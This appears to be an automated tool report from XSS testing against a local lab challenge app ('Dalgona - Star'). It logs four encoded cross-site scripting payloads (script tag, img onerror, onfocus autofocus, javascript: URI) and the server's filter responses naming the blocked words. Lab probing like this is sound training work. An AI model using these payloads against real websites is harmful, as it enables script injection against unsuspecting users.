# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: xss_payload_encoded_test
- **Call ID**: 3EQrQ2uqfODEIcu4LRSUym6wPg5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32815
concurrent: 4
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 8192
method: GET
paths: |-
    /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
    /page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E
    /page?name=%27%20onfocus=alert('XSS')%20autofocus=%27
    /page?name=javascript:alert('XSS')
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/4] /page?name=%27%20onfocus=alert('XSS')%20autofocus=%27 -> Status: 200, Size: 806 bytes
[info] [1/4] /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E -> Status: 200, Size: 811 bytes
[info] [4/4] /page?name=javascript:alert('XSS') -> Status: 200, Size: 811 bytes
[info] [2/4] /page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E -> Status: 200, Size: 812 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3095827602.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%27%20onfocus=alert('XSS')%20autofocus=%27
Status: 200
Size: 806 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:13:34 GMT
Content-Length: 806


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: '''</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:13:34 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=javascript:alert('XSS')
Status: 200
Size: 811 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:13:34 GMT
Content-Length: 811


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%22%3E%3Cimg%20src=x%20onerror=alert('XSS')%3E
Status: 200
Size: 812 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 30 May 2026 06:13:34 GMT
Content-Length: 812


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onerror'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%27%20onfocus=alert('XSS')%20autof...   200      806       
[info] 1      /page?name=%3Cscript%3Ealert('XSS')%3C/script%3E   200      811       
[info] 4      /page?name=javascript:alert('XSS')                 200      811       
[info] 2      /page?name=%22%3E%3Cimg%20src=x%20onerror=ale...   200      812       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
